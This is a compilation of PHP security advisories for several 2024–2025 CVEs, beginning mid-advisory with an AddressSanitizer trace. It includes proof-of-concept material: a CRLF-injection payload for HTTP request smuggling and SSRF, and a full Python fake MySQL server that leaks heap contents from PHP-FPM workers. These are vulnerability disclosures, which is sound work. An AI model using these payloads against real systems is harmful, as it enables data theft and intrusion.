Shadow bytes around the buggy address:
  0x50600001ea00: 00 00 00 fa fa fa fa fa 00 00 00 00 00 00 00 00
  0x50600001ea80: fa fa fa fa 00 00 00 00 00 00 00 00 fa fa fa fa
  0x50600001eb00: 00 00 00 00 00 00 00 00 fa fa fa fa 00 00 00 00
  0x50600001eb80: 00 00 00 00 fa fa fa fa 00 00 00 00 00 00 00 00
  0x50600001ec00: fa fa fa fa fd fd fd fd fd fd fd fd fa fa fa fa
=>0x50600001ec80: 00 00 00 00 00 00 00 fa fa fa fa fa fd fd fd[fd]
  0x50600001ed00: fd fd fd fd fa fa fa fa 00 00 00 00 00 00 05 fa
  0x50600001ed80: fa fa fa fa 00 00 00 00 00 00 00 04 fa fa fa fa
  0x50600001ee00: fa fa fa fa fa fa fa fa fa fa fa fa fa fa fa fa
  0x50600001ee80: fa fa fa fa fa fa fa fa fa fa fa fa fa fa fa fa
  0x50600001ef00: fa fa fa fa fa fa fa fa fa fa fa fa fa fa fa fa
Shadow byte legend (one shadow byte represents 8 application bytes):
  Addressable:           00
  Partially addressable: 01 02 03 04 05 06 07
  Heap left redzone:       fa
  Freed heap region:       fd
  Stack left redzone:      f1
  Stack mid redzone:       f2
  Stack right redzone:     f3
  Stack after return:      f5
  Stack use after scope:   f8
  Global redzone:          f9
  Global init order:       f6
  Poisoned by user:        f7
  Container overflow:      fc
  Array cookie:            ac
  Intra object redzone:    bb
  ASan internal:           fe
  Left alloca redzone:     ca
  Right alloca redzone:    cb
==82343==ABORTING
```

### Impact

CLI server should not be used in production but there is still risk for developers running the CLI server. It may be possible to exploit it  if the server only listens on localhost. E.g. a web page may trick your browser into sending a request to localhost. So developers running the CLI server could be attacked by tricking them into visiting a malicious web page. There might be other impact but it's not exactly clear about the likeliness of this attack.








## GHSA-r977-prxv-hc43 — Single byte overread with convert.quoted-printable-decode filter
- CVE: CVE-2024-11233 | Severity: medium | CVSS: 4.8 `CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:L/I:N/A:L` | CWE: CWE-122
- Published: 2024-11-21T18:15:14Z | URL: https://github.com/php/php-src/security/advisories/GHSA-r977-prxv-hc43
- Affected /: vulnerable < 8.1.31 patched 8.1.31
- Affected /: vulnerable < 8.2.26 patched 8.2.26
- Affected /: vulnerable < 8.3.14 patched 8.3.14
- Credits: frostb1ten

### Summary
A memory-related vulnerability in PHP’s filter handling system, particularly when processing input with convert.quoted-printable-decode filters, leads to a segmentation fault. This vulnerability is triggered through specific sequences of input data, causing PHP to crash. When exploited, it allows an attacker to extract a single byte of data from the heap or cause a DoS.


### Details
The issue is caused by a missing bound check.

The crash is reliably detected by AddressSanitizer (ASAN), which reports a segmentation fault caused by a read memory access violation. This suggests that there may be an out-of-bounds read or a use-after-free condition in the affected filters. Below is an example stack trace as detected by ASAN:

```
AddressSanitizer: SEGV on unknown address 0x7ffff4200000 (pc 0x55555635d5b4 bp 0x000000000001 sp 0x7fffffff9e20 T0)
The signal is caused by a READ memory access.
#0 0x55555635d5b4 in php_conv_qprint_decode_convert (/php-8.3.13/sapi/cli/php+0xf5d5b4)
#1 0x555556355e00 in strfilter_convert_append_bucket (/php-8.3.13/sapi/cli/php+0xf55e00)
#2 0x55555635507d in strfilter_convert_filter (/php-8.3.13/sapi/cli/php+0xf5507d)
...
```

### PoC
1. Set to not detect leaks 
`export ASAN_OPTIONS=detect_leaks=0`

2. Run the following with the 2 attached files against php compiled with ASAN in [php_crash.zip](https://github.com/user-attachments/files/17654396/php_crash.zip)
`cat ./php_crash | ./sapi/cli/php poc.php`

3. Note the ASAN trace once the final output his the echo implode
```
root@32fbd16f3ed1:/php-8.3.13# cat php_crash | ./sapi/cli/php zlib_fuzz.php
Warning: file_get_contents(): Unable to locate filter "bzip2.compress" in /php-8.3.13/zlib_fuzz.php on line 25

Warning: file_get_contents(): Unable to create filter (bzip2.compress) in /php-8.3.13/zlib_fuzz.php on line 25

Warning: file_get_contents(): Unable to locate filter "bzip2.decompress" in /php-8.3.13/zlib_fuzz.php on line 25

Warning: file_get_contents(): Unable to create filter (bzip2.decompress) in /php-8.3.13/zlib_fuzz.php on line 25
AddressSanitizer:DEADLYSIGNAL
=================================================================
==1558930==ERROR: AddressSanitizer: SEGV on unknown address 0x7ffff4200000 (pc 0x55555635d5b4 bp 0x000000000001 sp 0x7fffffff9e40 T0)
==1558930==The signal is caused by a READ memory access.
    #0 0x55555635d5b4 in php_conv_qprint_decode_convert /php-8.3.13/ext/standard/filters.c:999:46
    #1 0x555556355e00 in strfilter_convert_append_bucket /php-8.3.13/ext/standard/filters.c
    #2 0x55555635507d in strfilter_convert_filter /php-8.3.13/ext/standard/filters.c:1525:7
    #3 0x5555563f7b0f in _php_stream_fill_read_buffer /php-8.3.13/main/streams/streams.c:583:14
    #4 0x5555563f942e in _php_stream_read /php-8.3.13/main/streams/streams.c:747:8
    #5 0x555556400a9c in _php_stream_copy_to_mem /php-8.3.13/main/streams/streams.c:1580:16
    #6 0x5555561ced5e in zif_file_get_contents /php-8.3.13/ext/standard/file.c:445:18
    #7 0x555556887bae in ZEND_DO_ICALL_SPEC_RETVAL_USED_HANDLER /php-8.3.13/Zend/zend_vm_execute.h:1337:2
    #8 0x5555566e729b in execute_ex /php-8.3.13/Zend/zend_vm_execute.h:57007:7
    #9 0x5555566e7e95 in zend_execute /php-8.3.13/Zend/zend_vm_execute.h:61604:2
    #10 0x5555565f7adb in zend_execute_scripts /php-8.3.13/Zend/zend.c:1893:4
    #11 0x55555639c646 in php_execute_script /php-8.3.13/main/main.c:2528:13
    #12 0x555556c29b97 in do_cli /php-8.3.13/sapi/cli/php_cli.c:966:5
    #13 0x555556c270aa in main /php-8.3.13/sapi/cli/php_cli.c:1341:18
    #14 0x7ffff75301c9 in __libc_start_call_main csu/../sysdeps/nptl/libc_start_call_main.h:58:16
    #15 0x7ffff753028a in __libc_start_main csu/../csu/libc-start.c:360:3
    #16 0x555555803bc4 in _start (/php-8.3.13/sapi/cli/php+0x403bc4) (BuildId: 712b3d4fbdcb978a011679cd1c90ada321af14cf)
```
AddressSanitizer can not provide additional info.
SUMMARY: AddressSanitizer: SEGV /php-8.3.13/ext/standard/filters.c:999:46 in php_conv_qprint_decode_convert
### Impact
It affects any systems that use these filters in sequence, especially those processing untrusted user input through php://filter. Systems leveraging this filter chain may be vulnerable to this overrun, and under specific conditions, there is a risk of DoS or information leakage.



## GHSA-5hqh-c84r-qjcv — Integer overflow in the firebird and dblib quoters causing OOB writes
- CVE: CVE-2024-11236 | Severity: medium | CVSS: None `None` | CWE: 
- Published: 2024-11-21T18:15:20Z | URL: https://github.com/php/php-src/security/advisories/GHSA-5hqh-c84r-qjcv
- Affected /: vulnerable < 8.1.31 patched 8.1.31
- Affected /: vulnerable < 8.2.26 patched 8.2.26
- Affected /: vulnerable < 8.3.14 patched 8.3.14

### Impact

The following code:
https://github.com/php/php-src/blob/5070fbf1613015e351bc4629ac7997b26359320b/ext/pdo_firebird/firebird_driver.c#L805-L808

and the following code:
https://github.com/php/php-src/blob/c34b37fe0b5c099fcf506c5400552d6bbb95cd79/ext/pdo_dblib/dblib_driver.c#L164-L174

Can cause integer overflow, or can become a value over `ZSTR_MAX_LEN` causing an overflow, which eventually turns into an OOB write. This is triggerable on 32-bit especially.


## GHSA-c5f2-jwm7-mmq2 — Configuring a proxy in a stream context might allow for CRLF injection in URIs
- CVE: CVE-2024-11234 | Severity: medium | CVSS: None `None` | CWE: CWE-93
- Published: 2024-11-21T18:15:25Z | URL: https://github.com/php/php-src/security/advisories/GHSA-c5f2-jwm7-mmq2
- Affected /: vulnerable < 8.1.31 patched 8.1.31
- Affected /: vulnerable < 8.2.26 patched 8.2.26
- Affected /: vulnerable < 8.3.14 patched 8.3.14
- Credits: LorenzoLeonardini

### Summary

Configuring a proxy in a [stream context](https://www.php.net/manual/en/stream.contexts.php) might allow for CRLF injection in URIs, resulting in HTTP request smuggling attacks.

### Details

When creating a stream using one of the available stream creation functions (e.g., `fopen`, `file`, `file_get_contents`...), developers can specify a custom stream context containing a set of parameters to use during the connection. One such parameter, in the case of HTTP and FTP streams, is `proxy`. The HTTP context options also include a `request_fulluri` boolean, which is required by some proxies to correctly forward the request.

While a normal request to `http://example.com/path/to/file?query` would results in the following HTTP request:

```http
GET /path/to/file?query HTTP/1.1
```

when setting `request_fulluri` to `true` we obtain:

```http
GET http://example.com/path/to/file?query HTTP/1.1
```

The vulnerability lies in the [implementation of `request_fulluri`](https://github.com/php/php-src/blob/0d616d1b82ca7609a7ece762cb8688d9bed74370/ext/standard/http_fopen_wrapper.c#L393), which just inserts the raw URI into the HTTP request line. In particular, this bypasses the normal [control characters sanitization](https://github.com/php/php-src/blob/0d616d1b82ca7609a7ece762cb8688d9bed74370/ext/standard/url.c#L53) usually performed [when parsing the URL](https://github.com/php/php-src/blob/0d616d1b82ca7609a7ece762cb8688d9bed74370/ext/standard/url.c#L323).

This means that, if the resource URI is under the partial control of an attacker, when the `request_fulluri` context parameter is true, a malicious actor could inject CRLF characters to perform a HTTP request smuggling attack.

Furthermore, if a non-HTTP stream sets a `proxy` parameter in the context (right now only the FTP context supports this), the `request_fulluri` parameter gets [automatically silently enabled](https://github.com/php/php-src/blob/0d616d1b82ca7609a7ece762cb8688d9bed74370/ext/standard/http_fopen_wrapper.c#L164) without the developer ever knowing.

Notice that, in the case of HTTP streams, setting a proxy is not strictly necessary, as the real issue is the `request_fulluri` parameter.

### PoC

We can test the raw query performed by PHP by simply using netcat in listening mode (`nc -lvnp 1337`).

When no proxy is configured, the malicious input is correctly sanitized (still producing an error due to the presence of unencoded spaces):

```php
$userinput = " HTTP/1.1\r\nHost: localhost:1337\r\n\r\nGET /admin HTTP/1.1\r\nHost: adminpanel\r\n\r\nGET /";

file_get_contents("http://localhost:1337/$userinput");
```

```http
GET / HTTP/1.1__Host: localhost:1337____GET /admin HTTP/1.1__Host: adminpanel____GET / HTTP/1.1
Host: localhost:1337
Connection: close
```

When using a proxy and setting `request_fulluri` to `true`, we get request smuggling:

```php
$opts = ['http' => ['proxy' => 'tcp://localhost:1337', 'request_fulluri' => true]];
$context = stream_context_create($opts);

$userinput = " HTTP/1.1\r\nHost: localhost:1337\r\n\r\nGET /admin HTTP/1.1\r\nHost: adminpanel\r\n\r\nGET /";

file_get_contents("http://localhost:1337/$userinput", false, $context);
```

```http
GET http://localhost:1337/ HTTP/1.1
Host: localhost:1337

GET /admin HTTP/1.1
Host: adminpanel

GET / HTTP/1.1
Host: localhost:1337
Connection: close
```

This also happens with HTTP proxies on FTP, without the `request_fulluri` parameter:

```php
$opts = ['ftp' => ['proxy' => 'tcp://localhost:1337']];
$context = stream_context_create($opts);

$userinput = " HTTP/1.1\r\nHost: localhost:1337\r\n\r\nGET /admin HTTP/1.1\r\nHost: adminpanel\r\n\r\nGET /";

file_get_contents("ftp://localhost:1337/$userinput", false, $context);
```

```http
GET ftp://localhost:1337/ HTTP/1.1
Host: localhost:1337

GET /admin HTTP/1.1
Host: adminpanel

GET / HTTP/1.1
Host: localhost:1337
Connection: close
```

### Impact

CLRF injection in the URI leads to Server Side Request Forgery attacks (SSRF), which allows an attacker to bypass security controls, access internal endpoints, and, since we control the `Host:` header, potentially access different hosts or machines.

Crafted requests can use any HTTP method and set any header to any value, including sensitive headers like `Authorization`, `Cookie`, `Origin`, or `Referer`.

Moreover, in some setups, the attacker might be able to read the HTTP response of each of the smuggled request.


## GHSA-g665-fm4p-vhff — OOB access in ldap_escape
- CVE: CVE-2024-8932 | Severity: medium | CVSS: None `None` | CWE: 
- Published: 2024-11-21T18:15:31Z | URL: https://github.com/php/php-src/security/advisories/GHSA-g665-fm4p-vhff
- Affected /: vulnerable < 8.1.31 patched 8.1.31
- Affected /: vulnerable < 8.2.26 patched 8.2.26
- Affected /: vulnerable < 8.3.14 patched 8.3.14
- Credits: Crispy-fried-chicken

### Impact

Uncontrolled long string inputs to `ldap_escape` on 32-bit systems can cause an integer overflow, resulting in an out-of-bounds write.

### Details

This issue affected HHVM prior to 4.56.2, all versions between 4.57.0 and 4.78.0, 4.79.0, 4.80.0, 4.81.0, 4.82.0, 4.83.0.
> Reference: https://nvd.nist.gov/vuln/detail/CVE-2020-1916
> Patch: https://github.com/facebook/hhvm/commit/abe0b29e4d3a610f9bc920b8be4ad8403364c2d4


## GHSA-h35g-vwh6-m678 — [Mysqlnd] Leak partial content of the heap through heap buffer over-read 
- CVE: CVE-2024-8929 | Severity: high | CVSS: None `None` | CWE: CWE-126, CWE-200, CWE-244, CWE-488
- Published: 2024-11-21T18:15:38Z | URL: https://github.com/php/php-src/security/advisories/GHSA-h35g-vwh6-m678
- Affected /: vulnerable < 8.1.31 patched 8.1.31
- Affected /: vulnerable < 8.2.26 patched 8.2.26
- Affected /: vulnerable < 8.3.14 patched 8.3.14
- Credits: Faeris95

### Summary
By connecting to a fake MySQL server or tampering with network packets and initiating a SQL Query, it is possible to abuse the function `static enum_func_status php_mysqlnd_rset_field_read` when parsing MySQL fields packets in order to include the rest of the heap content starting from the address of the cursor of the currently read buffer. 
Using PHP-FPM which stays alive between request, and between two different SQL query requests, as the previous buffer used to store received data from MySQL is not emptied and `malloc` allocates a memory region which is very near the previous one, one is able to extract the response content of the previous MySQL request from the PHP-FPM worker.

### Details

After the connection against a MySQL database is established, when initiating a SQL query, for example through `mysqli_query`, the expected response from the server is of the following format :
- A `column count` packet, describing the number of fields that are expected to be received;
- As much as `fields packets` as there are fields to be transmitted;
- An `intermediate EOF` packet, telling it is the end of the "fields packets";
- As much as `row packet` as there are entries to be transmitted.

The MySQL `fields` packets,  are parsed by the `static enum_func_status php_mysqlnd_rset_field_read` defined in `/ext/mysqlnd/mysqlnd_wireprotocol.c`. 

Here are the interesting parts : 
``` C
static enum_func_status
php_mysqlnd_rset_field_read(MYSQLND_CONN_DATA * conn, void * _packet)
{
	MYSQLND_PACKET_RES_FIELD *packet = (MYSQLND_PACKET_RES_FIELD *) _packet;
	MYSQLND_ERROR_INFO * error_info = conn->error_info;
	MYSQLND_PFC * pfc = conn->protocol_frame_codec;
	MYSQLND_VIO * vio = conn->vio;
	MYSQLND_STATS * stats = conn->stats;
	MYSQLND_CONNECTION_STATE * connection_state = &conn->state;
	const size_t buf_len = pfc->cmd_buffer.length;
	size_t total_len = 0;
	zend_uchar * const buf = (zend_uchar *) pfc->cmd_buffer.buffer;
	const zend_uchar * p = buf;
	const zend_uchar * const begin = buf;
	char *root_ptr;
	zend_ulong len;
	MYSQLND_FIELD *meta;
  
       ...

// We learn here that it is not supposed to support COM_FIELD_LIST anymore.
	if (ERROR_MARKER == *p) {
		/* Error */
		p++;
		BAIL_IF_NO_MORE_DATA;
		php_mysqlnd_read_error_from_line(p, packet->header.size - 1,
										 packet->error_info.error, sizeof(packet->error_info.error),
										 &packet->error_info.error_no, packet->error_info.sqlstate
										);
		DBG_ERR_FMT("Server error : (%u) %s", packet->error_info.error_no, packet->error_info.error);
		DBG_RETURN(PASS);
	} else if (EODATA_MARKER == *p && packet->header.size < 8) {
		/* Premature EOF. That should be COM_FIELD_LIST. But we don't support COM_FIELD_LIST anymore, thus this should not happen */
		DBG_ERR("Premature EOF. That should be COM_FIELD_LIST");
		php_error_docref(NULL, E_WARNING, "Premature EOF in result field metadata");
		DBG_RETURN(FAIL);
	}

      ...

      // Parsing logic of the field packet

      ...

	/*
	  def could be empty, thus don't allocate on the root.
	  NULL_LENGTH (0xFB) comes from COM_FIELD_LIST when the default value is NULL.
	  Otherwise the string is length encoded.
	*/
	if (packet->header.size > (size_t) (p - buf) &&
		(len = php_mysqlnd_net_field_length(&p)) &&
		len != MYSQLND_NULL_LENGTH)
	{
		BAIL_IF_NO_MORE_DATA;
		DBG_INF_FMT("Def found, length " ZEND_ULONG_FMT, len);
		meta->def = packet->memory_pool->get_chunk(packet->memory_pool, len + 1);
		memcpy(meta->def, p, len);
		meta->def[len] = '\0';
		meta->def_length = len;
		p += len;
	}

}
```

We can read in the second code block that `COM_FIELD_LIST` is not supported anymore. However, after the packet is parsed, the third code block tries to parse a `def` fields which is supposed to define the default values. However, it is used for `COM_FIELD_LIST` requests, as per the [MySQL documentation](https://dev.mysql.com/doc/dev/mysql-server/latest/page_protocol_com_query_response_text_resultset_column_definition.html#sec_protocol_com_query_response_text_resultset_column_definition_320).

Using a specifically crafted packet, we can enter the last code block, by :
- Adjusting the size of the packet header to read the malicious data;
- Adding a length field at the end which is not equal to  `MYSQLND_NULL_LENGTH`
- Adding a byte, so that macro `BAIL_IF_NO_MORE_DATA`, which verifies if `((p - begin) > packet->header.size))` doesn't redirect the control flow.

In this code block: 
- `len` now contains our arbitrary length value;
- `BAIL_IF_NO_MORE_DATA` is then called, however `p`, the cursor on the buffer, has not been modified for now and the macro is not called anymore until the end of the function;
- A memory area of size `len + 1` is allocated and the address is assigned to `meta->def`, which is returned to the end user;
- `meta->def` is filled up with `len` bytes, read from `p`. 

However, `p` points to a buffer that is `(p - pfc->cmd_buffer.buffer)` bytes length, and `pfc->cmd_buffer.buffer` points to a memory area of 4096 bytes. As `len` can be decoded as a `uint_32t`, its value can be much more higher, allowing to over-read `pfc->cmd_buffer.buffer`.
This result in adding to the MySQL server response the remaining data contains in the buffer, and the data on the heap up to `len - (4096 - (p - pfc->cmd_buffer.buffer)))`.

As the buffer used to store the `MySQL` response is not emptied after each request after being deallocated, and memory allocation with the `libc` function `malloc` almost everytime allocate a chunk located very close from the previous allocated memory area, one is able to retrieve content from earlier SQL queries by taking advantage of PHP-FPM workers, which continues running between requests and hold onto some contextual data.

During our tests, we were able to extract the content of previous SQL Query response from the memory of the PHP-FPM Worker.

### PoC
 - Start PHP-FPM with a worker pool of one worker;
 - Start a regular MySQL server with some data to be queried from;
 - Start a fake MySQL server that replies with the minimum required data and a malicious `field packet` by:
     - Adding the number of bytes we want to extract, encoded on 4 bytes;
     - Adding some filler (1 byte) data so that `BAIL_IF_NO_MORE_DATA;` doesn't exit the current control flow;
     - Modifying the packet length according to the added data.
 
- Make a request against the fake server: some data are extracted like authentication method and some of the used salt to authenticate;
- Make a legit request;
- Make a request against the fake server again, data from the previous response are added to the content.

The PHP script I used : 

``` PHP
<?php
	$port = intval($_GET["port"], 10);
	$servername = "";
	$username = "";
	$password = "";

	$conn = mysqli_init();
	$conn->real_connect($servername, $username, $password, 'audit', $port, '');

	$result = $conn->query("SELECT * from users");
	$all_fields = $result->fetch_fields();
	var_dump($result->fetch_all());
	echo(get_object_vars($all_fields[0])["def"]);
?>
```

A Python script that can be used as a fake server : 

``` PYTHON
#!/usr/bin/env python

import socket

ADDRESS = '127.0.0.1'
PORT = 3307


class Packet(dict):
    def __setattr__(self, name: str, value: str | bytes) -> None:
        self[name] = value

    def __repr__(self):
        return self.to_bytes()

    def to_bytes(self):
        return b"".join(v if isinstance(v, bytes) else bytes.fromhex(v) for v in self.values())


class MySQLPacketGen():

    @property
    def server_ok(self):
        sg = Packet()
        sg.full = "0700000200000002000000"

        return sg

    @property
    def server_greetings(self):
        sg = Packet()
        sg.packet_length =  "580000" 
        sg.packet_number =  "00" 
        sg.proto_version = "0a"
        sg.version = b'5.5.5-10.5.18-MariaDB\x00'
        sg.thread_id = "03000000"
        sg.salt = "473e3f6047257c6700"
        sg.server_capabilities = 0b1111011111111110.to_bytes(2, 'little')
        sg.server_language = "08" #latin1 COLLATE latin1_swedish_ci
        sg.server_status = 0b000000000000010.to_bytes(2, 'little')
        sg.extended_server_capabilities = 0b1000000111111111.to_bytes(2, 'little')
        sg.auth_plugin = "15"
        sg.unused = "000000000000"
        sg.mariadb_extended_server_capabilities = 0b1111.to_bytes(4, 'little')
        sg.mariadb_extended_server_capabilities_salt = "6c6b55463f49335f686c643100"
        sg.mariadb_extended_server_capabilities_auth_plugin = b'mysql_native_password'

        return sg

    @property
    def server_tabular_query_response(self):
        qr1 = Packet() #column count
        qr1.packet_length = "010000"
        qr1.packet_number = "01"
        qr1.field_count = "01"

        qr2 = Packet() #field packet
        qr2.packet_length = "180000" 
        qr2.packet_number = "02"
        qr2.catalog_length_plus_name = "0164"
        qr2.db_length_plus_name = "0164"
        qr2.table_length_plus_name = "0164"
        qr2.original_t = "0164"
        qr2.name_length_plus_name = "0164" 
        qr2.original_n = "0164" 
        qr2.canary = "0c"
        qr2.charset = "3f00"
        qr2.length = "0b000000"
        qr2.type = "03"
        qr2.flags = "0350"
        qr2.decimals = "000000"

        qr3 = Packet() #intermediate EOF
        qr3.full = "05000003fe00002200"

        qr4 = Packet() #row packet
        qr4.full = "0400000401350174"

        qr5 = Packet() #response EOF
        qr5.full = "05000005fe00002200"

        return (qr1, qr2, qr3, qr4, qr5)


class MySQLConn():
    def __init__(self, socket: socket):
        self.pg = MySQLPacketGen()
        self.conn, addr = socket.accept()
        print(f"[*] Connection from {addr}")

    def send(self, payload, message=None):
        print(f"[*] Sending {message}")
        self.conn.send(payload)

    def read(self, bytes_len=1024):
        data = self.conn.recv(bytes_len)
        if (data):
            print(f"[*] Received {data}")

    def close(self):
        self.conn.close()

    def send_server_greetings(self):
        self.send(self.pg.server_greetings.to_bytes(), "Server Greeting")

    def send_server_ok(self):
        self.send(self.pg.server_ok.to_bytes(), "Server OK")

    def send_server_tabular_query_response(self):
        self.send(b''.join(s.to_bytes() for s in self.pg.server_tabular_query_response), "Tabular response")


def tabular_response_read_heap(m: MySQLConn):
    rh = m.pg.server_tabular_query_response

    # Length of the packet is modified to include the next added data
    rh[1].packet_length = "1e0000"

    # We add a length field encoded on 4 bytes which evaluates to 65536. If the process crashes because
    # the heap has been overread, lower this value.
    rh[1].extra_def_size = "fd000001"  # 65536

    # Filler
    rh[1].extra_def_data = "aa"

    trrh = b''.join(s.to_bytes() for s in rh)

    m.send_server_greetings()
    m.read()
    m.send_server_ok()
    m.read()
    m.send(trrh, "Malicious Tabular Response [Extract heap through buffer overread]")
    m.read(65536)


def main():
    with socket.create_server((ADDRESS, PORT), family=socket.AF_INET, backlog=1) as server:
        while(True):
            msql = MySQLConn(server)
            tabular_response_read_heap(msql)
            msql.close()


main()

```

### Other problems

This is unfortunately the only place where such over-read is possible. After thorough investigation, following places have been found with a similar problem:

- RESP packet upsert filename
- OK packet message
- RESP packet for stmt row data
  - ps_fetch_from_1_to_8_bytes
  - ps_fetch_float
  - ps_fetch_double
  - ps_fetch_time
  - ps_fetch_date
  - ps_fetch_datetime
  - ps_fetch_string
  - ps_fetch_bit
- RESP packet for query row data (just possible overflow on 32bit)


### Impact
In order to exploit this vulnerability, one needs to be able to control the address of the MySQL target or execute its own script using the context on an existing PHP-FPM worker pool.
The heap content, starting from some bytes after the beginning of the buffer used to stores MySQL response can be extracted and send back to the user that initiates a SQL Query. 
For example, during our tests, we were able to extract the content of the previous SQL query response.

#### Example scenario

You're a hosting provider and you offer a bunch of services like managed databases and VPS's (not uncommon).
As a hosting provider, you may want to offer tools to your users to manage databases, something like phpmyadmin (or alike) (not uncommon). As a user, you have the choice of setting up a database yourself on a VPS hosted by that hosting provider. You could setup a malicious database server. Many different people may use the database management software, but that software connects to many different database servers; including the malicious one you set up. Your malicious database server can now trick that database management software (that different users use) to leak data of other users.



## GHSA-v8xr-gpvj-cx9g — Header parser of `http` stream wrapper does not handle folded headers
- CVE: CVE-2025-1217 | Severity: medium | CVSS: None `None` | CWE: 
- Published: 2025-03-13T17:43:52Z | URL: https://github.com/php/php-src/security/advisories/GHSA-v8xr-gpvj-cx9g
- Affected /: vulnerable < 8.1.32 patched 8.1.32
- Affected /: vulnerable < 8.2.28 patched 8.2.28
- Affected /: vulnerable < 8.3.18 patched 8.3.19
- Affected /: vulnerable < 8.4.5 patched 8.4.5
- Credits: TimWolla

### Summary

The header parser of the `http` stream wrapper does not handle folded headers and passes incorrect MIME types to an attached stream notifier.

### Details

The header parser of the `http` stream parser does not understand that a header line beginning with whitespace continues the previous header and instead considers every newline to be a header separator.

This has two consequences:

1. The `STREAM_NOTIFY_MIME_TYPE_IS` notification might report an incorrect MIME type, if the `content-type` header is a folded header.
2. The `$http_response_header` array contains the header continuation lines as they appear on-the-wire, requiring userland code to be aware of folded headers and violating [RFC9112#5.2](https://datatracker.ietf.org/doc/html/rfc9112#section-5.2), which specifies:
    > A user agent that receives an [obs-fold](https://datatracker.ietf.org/doc/html/rfc9112#line.folding) in a response message that is not within a "message/http" container MUST replace each received [obs-fold](https://datatracker.ietf.org/doc/html/rfc9112#line.folding) with one or more [SP](https://datatracker.ietf.org/doc/html/rfc9112#core.rules) octets prior to interpreting the field value.

### PoC

```php
<?php
function stream_notification_callback($notification_code, $severity, $message, $message_code, $bytes_transferred, $bytes_max) {
    switch($notification_code) {
        case STREAM_NOTIFY_MIME_TYPE_IS:
            echo "Found the mime-type: ", $message, PHP_EOL;
            break;
    }
}

$ctx = stream_context_create();
stream_context_set_params($ctx, array("notification" => "stream_notification_callback"));
var_dump(file_get_contents("http://127.0.0.1:8080", false, $ctx));
var_dump($http_response_header);
```

Running against:

```
printf "HTTP/1.0 200 Ok\r\nContent-Type: text/html;\r\n    charset=utf-8\r\n\r\nbody\r\n" |nc -l 0.0.0.0 8080
```

results in:

```
Found the mime-type: text/html;
string(6) "body
"
array(3) {
  [0]=>
  string(15) "HTTP/1.0 200 Ok"
  [1]=>
  string(24) "Content-Type: text/html;"
  [2]=>
  string(17) "    charset=utf-8"
}
```

being printed (after killing `nc` with Ctrl+C), thus missing the `charset` within the mime type.

### Impact

Users of the `http` stream wrapper might interpret the response with an incorrect MIME type and more generally might misparse the response, for example by incorrectly determining which response headers belong to the final response if a redirect happened.

## GHSA-pcmh-g36c-qc44 — Streams HTTP wrapper does not fail for headers with invalid name and no colon
- CVE: CVE-2025-1734 | Severity: medium | CVSS: None `None` | CWE: 
- Published: 2025-03-13T17:43:58Z | URL: https://github.com/php/php-src/security/advisories/GHSA-pcmh-g36c-qc44
- Affected /: vulnerable < 8.1.32 patched 8.1.32
- Affected /: vulnerable < 8.2.28 patched 8.2.28
- Affected /: vulnerable < 8.3.18 patched 8.3.19
- Affected /: vulnerable < 8.4.5 patched 8.4.5

The headers without colon are currently returned without in `$http_response_header`. It means that something like:

```
printf "HTTP/1.0 200 Ok\r\nContent-Type: text/html\r\nWrong-Header\r\nGood-Header: test\r\n\r\nbody\r\n" |nc -l 0.0.0.0 8000
```

results in following  `$http_response_header`

```
array(4) {
  [0]=>
  string(15) "HTTP/1.0 200 Ok"
  [1]=>
  string(23) "Content-Type: text/html"
  [2]=>
  string(12) "Wrong-Header"
  [3]=>
  string(17) "Good-Header: test"
}
```

In addition headers that contain a space in header name (before the colon) will also not fail which is not allowed by RFC.

### Impact

This can allow issues in the application when parsing the array - e.g. application could consider it as a valid header or as a continuation of the previous one (currently folding header are misbehaving so there could be some logic for that in the application that could result in a security issue). So some sort of request smuggling could be possible in this case

### Workarounds

Users can add a special handling of `$http_response_header`. No notification is triggered for this sort of header so no extra handling there is needed.


## GHSA-52jp-hrpf-2jff — Stream HTTP wrapper truncate redirect location to 1024 bytes
- CVE: CVE-2025-1861 | Severity: medium | CVSS: None `None` | CWE: 
- Published: 2025-03-13T17:44:03Z | URL: https://github.com/php/php-src/security/advisories/GHSA-52jp-hrpf-2jff
- Affected /: vulnerable < 8.1.32 patched 8.1.32
- Affected /: vulnerable < 8.2.28 patched 8.2.28
- Affected /: vulnerable < 8.3.18 patched 8.3.19
- Affected /: vulnerable < 8.4.5 patched 8.4.5

There is currently limit on the location value size caused by limited size of the location buffer to 1024. However as per https://www.rfc-editor.org/rfc/rfc9110#name-uri-references , the limit is recommended to 8000. The browser limit is usually around 2048 so 1024 is really too low and it might have a real impact in practice.

### Impact

The URI truncation might result in omitting some critical information (e.g. from the query) or even redirection to other resources. It could even result in DOS of the remote site if the trucated URL results in error.

### Workarounds

There is no real workaround for this



## GHSA-hgf5-96fm-v528 — Stream HTTP wrapper header check might omit basic auth header
- CVE: CVE-2025-1736 | Severity: medium | CVSS: None `None` | CWE: 
- Published: 2025-03-13T17:44:08Z | URL: https://github.com/php/php-src/security/advisories/GHSA-hgf5-96fm-v528
- Affected /: vulnerable < 8.1.32 patched 8.1.32
- Affected /: vulnerable < 8.2.28 patched 8.2.28
- Affected /: vulnerable < 8.3.18 patched 8.3.19
- Affected /: vulnerable < 8.4.5 patched 8.4.5

### Details

Currently the header check in `check_has_header` does not verify `\r` which could potentially lead to some misbehaviour if only `\n` is used in the header value. If this value is provided by user and not checked properly (e.g. it can be cookie value and it is not unlikely it could be taken from the user input (at least partially)), then it could specify it like for example `Cookie: x=y\nauhtorization:x\r\n`. If the URL has user part in it, then this can disable sending of that authorization header. That could potentially impact the result and lead potentially to DoS or potentially to some unexpected issues.

### Impact

Preventing authorization header to be sent.

There are also some implication for other headers like user-agent and other checked by this functions. The impact is less likely but there could be possibly some security implications as well.

## GHSA-p3x9-6h7p-cgfc — libxml streams use wrong `content-type` header when requesting a redirected resource
- CVE: CVE-2025-1219 | Severity: medium | CVSS: None `None` | CWE: 
- Published: 2025-03-13T17:44:17Z | URL: https://github.com/php/php-src/security/advisories/GHSA-p3x9-6h7p-cgfc
- Affected /: vulnerable < 8.1.32 patched 8.1.32
- Affected /: vulnerable < 8.2.28 patched 8.2.28
- Affected /: vulnerable < 8.3.18 patched 8.3.19
- Affected /: vulnerable < 8.4.5 patched 8.4.5
- Credits: TimWolla

### Summary

When requesting a HTTP resource using the DOM or SimpleXML extensions, the wrong `content-type` header is used to determine the charset when the requested resource performs a redirect.

### Details

When the HTTP stream wrapper follows a redirect, it does not clear the list of captured headers before performing the following requests. This means in the returned array containing the response headers, the headers of multiple requests are stored one after each other. The final request comes last in this array.

